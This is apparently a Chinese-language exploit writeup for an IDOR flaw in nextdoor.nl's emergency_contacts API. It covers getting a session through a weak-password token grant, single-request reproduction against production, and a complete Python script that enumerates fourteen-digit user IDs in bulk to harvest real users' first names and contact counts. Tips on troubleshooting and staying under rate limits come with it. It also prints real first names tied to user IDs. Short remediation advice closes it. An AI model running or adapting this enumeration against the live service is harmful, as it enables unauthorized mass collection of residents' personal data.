# nextdoor.nl 独立部署 /api/profile/{legacy_id}/emergency_contacts/ IDOR（批量用户枚举）

## 0. 与 KB 811（nextdoor.com 主站）的关系
同一路径形态、同一类缺陷，但 **不是同一个部署**：
- 用户库互不相通：`.com` 的 pid（1 / 10000000 / 246883645 等）在 `.nl` 一律 404。
- id 空间不同：`.nl` 是 14 位 legacy id（示例段 `17592193900374`–`17592194000000`），`.com` 是 1–2.46 亿自增 id。
- 会话获取链不同：`.com` 走匿名 GraphQL createAccount，`.nl` 必须走 `auth.nextdoor.com` password grant → `POST https://nextdoor.nl/session/`。
- 命中 `.com` 时不要直接套 `.nl` 的 id 段，反之亦然。

## 1. 前置条件
- HTTPS 可达 `nextdoor.nl` 与 `auth.nextdoor.com`。
- **任意一个已登录的 `.nextdoor.nl` 会话**：Cookie `ndbr_at` / `ndbr_idt` / `ndbr_adt`（Domain=.nextdoor.nl）。该会话可由公开的 `auth.nextdoor.com` password grant 弱口令直接换取（口令清单见同任务 KB 817，本文不落原值）。
- 无需 ADID，无需 CSRF，无需与目标用户存在任何关系（好友/同城/同组都不需要）。
- 读接口不校验 CSRF；只有 `/session/` 那一步需要 `X-CSRFToken`。
- 本机有 TUN / fake-IP / 全局代理时：curl 加 `--noproxy '*'`，python requests 设 `trust_env=False`，否则代理拦截页会造成假阴性。

## 2. 获取 .nl 会话（三步）
### 2.1 取 csrftoken（匿名）
```bash
curl.exe -sS --noproxy '*' -D - -o NUL -c cj.txt https://nextdoor.nl/login/
# 从响应头 / Cookie 罐取 csrftoken
```

### 2.2 password grant 换 token
```bash
curl.exe -sS --noproxy '*' -X POST https://auth.nextdoor.com/v2/token \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'grant_type=password&client_id=NEXTDOOR-WEB&username=<WEAK_TEST_ACCOUNT>&password=<REDACTED>&scope=openid%20email'
```
期望 200，返回 `access_token` + `id_token`。

### 2.3 投给 .nl 会话网关
```bash
curl.exe -sS --noproxy '*' -X POST https://nextdoor.nl/session/ \
  -H 'Content-Type: application/vnd.nextdoor/schema/session-request.v1+json' \
  -H 'X-CSRFToken: <csrftoken>' \
  --data '{"session_type":"cookie","access_token":"<AT>","id_token":"<IDT>"}'
```
期望 **204 No Content**，并 `Set-Cookie: ndbr_at=...; ndbr_idt=...; ndbr_adt=...; Domain=.nextdoor.nl`。

核对会话可用：`GET https://nextdoor.nl/api/gql/` 的 `me` 应回显 `user_<14位pid>`。

## 3. 三步复现（单发）
### 3.1 自身基线
```
GET https://nextdoor.nl/api/profile/<SELF_PID>/emergency_contacts/
Cookie: ndbr_at=<REDACTED>; ndbr_idt=<REDACTED>; ndbr_adt=<REDACTED>
```
期望：200，`is_own_profile:true`，且只有此时 `contacts` 明细被填充。

### 3.2 换成他人 14 位 legacy id（核心）
```
GET https://nextdoor.nl/api/profile/17592193900402/emergency_contacts/
```
实测响应（200，Content-Type 有时是 `text/plain`，正文仍是 JSON）：
```json
{"is_enabled": true,
 "help_url": "https://help.nextdoor.com/s/article/How-to-add-emergency-contacts?language=nl_NL",
 "is_own_profile": false,
 "first_name": "Madeleine",
 "contact_count": 2,
 "emergency_phone_number": "112",
 "pronouns": 2}
```
服务端只按 path 中的数字 id 查库，不校验 id 是否属于当前 Viewer；`is_own_profile:false` 只是展示标志，不阻断数据返回。`emergency_phone_number` 是被查账号自己填的求助号码（如 112），不是手机号。

### 3.3 阴性对照（存在性 oracle）
```
GET https://nextdoor.nl/api/profile/17592193903000/emergency_contacts/
```
期望：
```
HTTP/1.1 404
{"error": "not_found", "error_description": "User not found."}   # 62 B
```

### 3.4 匿名对照
```
GET https://nextdoor.nl/api/profile/17592193900402/emergency_contacts/   # 不带 Cookie
```
期望：
```
HTTP/1.1 403
{"error": "forbidden", "error_description": "Gebruikersprofiel is verplicht."}   # 78 B
```
→ 需要"任意已登录态"，但该登录态可由公开弱口令 grant 换取，且不看 viewer 与目标的关系。

## 4. 批量枚举脚本
```python
#!/usr/bin/env python3
# nextdoor.nl /api/profile/{legacy_id}/emergency_contacts/ IDOR 批量枚举
# python nextdoor_nl_emergency_contacts_enum.py \
#   --cookie 'ndbr_at=...; ndbr_idt=...; ndbr_adt=...' \
#   --start 17592193900000 --end 17592194000000 --sleep 0.5 --out nl_enum.jsonl
import argparse, json, sys, time
import requests

API = "https://nextdoor.nl/api/profile/{}/emergency_contacts/"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/124.0 Safari/537.36")


def probe(s, pid):
    for attempt in range(3):
        try:
            r = s.get(API.format(pid), timeout=20, allow_redirects=False)
        except Exception as e:
            return {"id": pid, "exists": None, "error": repr(e)[:160]}
        if r.status_code == 429:
            time.sleep(10 * (attempt + 1))
            continue
        break

    if r.status_code == 403:
        return {"id": pid, "exists": None, "status": 403, "body": r.text[:160]}
    if r.status_code == 404:
        return {"id": pid, "exists": False, "status": 404}
    if r.status_code != 200:
        return {"id": pid, "exists": None, "status": r.status_code, "body": r.text[:200]}
    try:
        j = r.json()
    except Exception:
        return {"id": pid, "exists": None, "status": 200, "body": r.text[:200]}

    return {
        "id": pid,
        "exists": True,
        "status": 200,
        "is_own_profile": j.get("is_own_profile"),
        "first_name": j.get("first_name"),
        "contact_count": j.get("contact_count"),
        "emergency_phone_number": j.get("emergency_phone_number"),
    }


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--cookie", required=True,
                    help="ndbr_at=...; ndbr_idt=...; ndbr_adt=...")
    ap.add_argument("--start", type=int, default=17592193900000)
    ap.add_argument("--end", type=int, default=17592193901000)
    ap.add_argument("--sleep", type=float, default=0.5)
    ap.add_argument("--out", default="nl_enum.jsonl")
    args = ap.parse_args()

    s = requests.Session()
    s.trust_env = False                      # 排除本机代理/TUN 污染
    s.headers.update({
        "User-Agent": UA,
        "Accept": "application/json, text/plain, */*",
        "Referer": "https://nextdoor.nl/",
        "Cookie": args.cookie,
    })

    hits = missing = other = 0
    with open(args.out, "w", encoding="utf-8") as f:
        for pid in range(args.start, args.end + 1):
            rec = probe(s, pid)
            f.write(json.dumps(rec, ensure_ascii=False) + "\n")
            f.flush()
            if rec.get("exists") is True:
                hits += 1
                print(json.dumps(rec, ensure_ascii=False))
            elif rec.get("exists") is False:
                missing += 1
            else:
                other += 1
                if rec.get("status") == 403:
                    print("[!] 403 —— 会话失效，终止", file=sys.stderr)
                    break
                if rec.get("status") == 429:
                    print("[!] 429 —— 触发限速，终止", file=sys.stderr)
                    break
            time.sleep(args.sleep)

    print(f"[=] hit={hits} missing={missing} other={other} -> {args.out}",
          file=sys.stderr)


if __name__ == "__main__":
    main()
```

## 5. 判据
- **成立**：同一 Cookie 下，他人 14 位 id 返回 200 且 `is_own_profile:false`，`first_name` 随 id 变化；不存在的 id 返回 404 `not_found`；匿名返回 403。
- **不成立**：他人 id 也返回 `is_own_profile:true`，或所有 id 回同一个 `first_name`（参数被忽略/已修复）；404 与 200 不随 id 真实存在性稳定分叉；匿名态也能拿到首名。实测三者均与"不成立"相反。
- 命中密度：连续段 `17592193900374–406` 33 个 id 中 30 个 200（命中真实首名）；`17592193900400–459` 60 个 id 中 53 个 200（88.3%）→ NL 14 位 id 段近乎全量分配，可顺序扫。
- 远段抽样同样全命中：`17592193800000` / `17592193900000` / `17592193900100` / `17592193900500` / `17592193901000` / `17592193902000` / `17592193905000` / `17592193910000` / `17592193999999` / `17592194000000`。

## 6. 失败排查
- **403 `Gebruikersprofiel is verplicht.`**：Cookie 没带上或已过期。重新走 `/session/`；注意三个 Cookie（`ndbr_at`/`ndbr_idt`/`ndbr_adt`）要一起带。
- **/session/ 返回 403**：缺 `X-CSRFToken`，或 csrftoken 与 Cookie 罐不同步（每次都从 Cookie 罐读最新值）。
- **全部 404**：id 位数/前缀不对（NL 是 14 位，不是 .com 的 1–2.46 亿），或接口下线/改名。先打自己 pid 确认接口还活着。
- **429 / 验证码 / 直接断连**：降速到 0.5–1s，连续异常即停。实测 0.3–0.55s/发、60 发未触发任何限流。
- **拿到 HTML 拦截页**：本机代理/TUN 污染，`--noproxy '*'` / `trust_env=False`。
- **.com 的 pid 在 .nl 拿到 404**：正常，用户库不通，不代表接口坏了。

## 7. 危害边界与升级路径（实测阴性）
本接口单发仅回 7 字段摘要：`is_enabled / help_url / is_own_profile / first_name / contact_count / emergency_phone_number / pronouns`，**没有邮箱、没有手机号、没有联系人明细**（明细只在 `is_own_profile:true` 时填充）。

已探明打不通的方向（不要重复投入）：
- `https://user.nextdoor.nl/v1/profile/{pid}`、`user.nextdoor.com` 同类：带 Bearer 一律 TLS `UNEXPECTED_EOF`，用户资料数据面不可达。
- `api.nextdoor.nl` / `nextdoor.nl` 上另外 18 条资料路由（`/v1/profile`、`/v1/users`、`/api/profile/{id}/`、`/contacts/`、`/neighbors/`、`/phone/`、`/email/` 等）全部 404 站点兜底。
- `emergency_contacts` 的任意子路径按前缀返回同一份 7 字段摘要，取不到联系人明细。
- GraphQL 反查被 secure id 卡住：introspection 关闭；`UserProfile` 无 `firstName`/`phoneNumber`/`phone`/`address`（只有 `name{displayName,givenName,surnameInitial}`）；`Query.user(userId:)` 只接受 `secureUser_` 高熵 ID，传裸 legacy id 报 `1007 Invalid ID type, please use secure ID`；而本接口不返回 `secureUserId`。

→ 可利用上限：**批量导出全站用户存在性 + 真实首名 + 紧急联系人数量**（NL 独立部署用户库的 PII 收割），未取得手机号/邮箱/地址。

## 8. 修复建议
- 在 `emergency_contacts` 读取处强制校验 `path legacy_id == viewer 的 legacy_id`；他人 id 一律按"资料不可见"处理，且响应与不存在 id 不可区分（不要用 `is_own_profile` 这种展示标志当访问控制）。
- 整改 `auth.nextdoor.com` 的 password grant：失败锁定、强口令策略、设备校验；公开弱口令测试账号应立即停用/改密。
- 对按数字 legacy id 的接口统一加归属校验与速率限制（当前 60 发/18 秒无任何限流）。

## 9. 验证记录
2026-11-07，Windows 执行机 python313 + requests（工作目录 `tasks/29/i49782`，脚本 `nlenum.py` / `step5.py` / `step7.py`），经平台代理直连生产：
- 会话：`test@<REDACTED>` 经 `auth.nextdoor.com` password grant 换 token 后 `POST https://nextdoor.nl/session/` 落地（仅具 NL pid 17592193900375），全程未做任何 ADID 设置。
- 他人 id `17592193900402` → 200 `first_name=Madeleine, contact_count=2, is_own_profile=false`；`17592193900406` → 200 `Mark/1`。
- 连续段 33 个 id 中 30 个 200；另一批 60 个 id 中 53 个 200；0.3–0.55s/发，无 429。
- 不存在 id `17592193903000` → 404 62B；跨库 US id `246883645/1/10000000/99999999999999` 同样 404。
- 匿名（去 Cookie）→ 403 78B `Gebruikersprofiel is verplicht.`
- 自身 pid `17592193900375` → `is_own_profile:true`。